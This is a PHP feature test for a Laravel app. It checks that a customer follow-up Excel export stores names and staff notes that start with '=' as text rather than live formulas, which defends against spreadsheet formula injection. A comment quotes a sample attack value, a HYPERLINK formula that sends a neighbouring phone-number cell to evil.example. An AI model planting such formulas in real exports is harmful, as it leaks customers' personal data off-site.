<?php

namespace Tests\Feature;

use App\Exports\CustomerFollowUpExport;
use App\Services\CustomerFollowUpService;
use Illuminate\Http\Request;
use Illuminate\Support\Collection;
use Maatwebsite\Excel\Excel as ExcelFormat;
use Maatwebsite\Excel\Facades\Excel;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;
use Tests\TestCase;

/**
 * The follow-up sheet carries two columns the customer typed themselves: their
 * name and the staff note taken from them. CustomerFollowUpExport used to
 * extend Maatwebsite's own DefaultValueBinder and declare
 * WithCustomValueBinder, which replaced the project-wide
 * App\Support\SafeExcelValueBinder for every column but the phone one - so a
 * customer named =HYPERLINK("https://evil.example/?"&B2,"View") reached the
 * owner's Excel as a live formula, one click from sending the phone numbers
 * beside it off-site.
 *
 * ExportFormulaInjectionTest pins the binder itself on a throwaway class; this
 * one pins the real export.
 */
class CustomerFollowUpExportFormulaTest extends TestCase
{
    public function test_a_customer_name_starting_with_equals_is_exported_as_text(): void
    {
        // The real export class over one row; only the query is stood in for,
        // so the binder behaviour under test is the shipped one.
        $service = new class extends CustomerFollowUpService {
            public function all(string $group, ?string $search, ?string $sort = null): Collection
            {
                return collect([(object) [
                    'name'             => '=HYPERLINK("http://x","y")',
                    'country_code'     => '+880',
                    'phone'            => '1711111111',
                    'last_purchase_at' => '2026-11-01 10:00:00',
                    'purchase_count'   => 3,
                    'purchase_total'   => 1250.5,
                    'last_note'        => (object) ['note' => '=1+1'],
                    'last_sms_at'      => null,
                ]]);
            }
        };

        $export = new CustomerFollowUpExport($service, new Request(['group' => 'lapsed_7_14']));

        $file = tempnam(sys_get_temp_dir(), 'xlsx');
        file_put_contents($file, Excel::raw($export, ExcelFormat::XLSX));
        $sheet = IOFactory::load($file)->getActiveSheet();
        @unlink($file);

        // Row 1 is the headings; row 2 is the customer.
        $this->assertSame('=HYPERLINK("http://x","y")', $sheet->getCell('A2')->getValue());
        $this->assertSame(DataType::TYPE_STRING, $sheet->getCell('A2')->getDataType());

        // The note the staff member typed goes the same way.
        $this->assertSame('=1+1', $sheet->getCell('G2')->getValue());
        $this->assertSame(DataType::TYPE_STRING, $sheet->getCell('G2')->getDataType());

        // The column the class exists to protect still works: "+8801711..."
        // stays text, so the owner can call the number from the sheet.
        $this->assertSame('+8801711111111', $sheet->getCell('B2')->getValue());
        $this->assertSame(DataType::TYPE_STRING, $sheet->getCell('B2')->getDataType());

        // And a plain number is still a number, so the sheet adds up.
        $this->assertSame(DataType::TYPE_NUMERIC, $sheet->getCell('E2')->getDataType());
    }
}
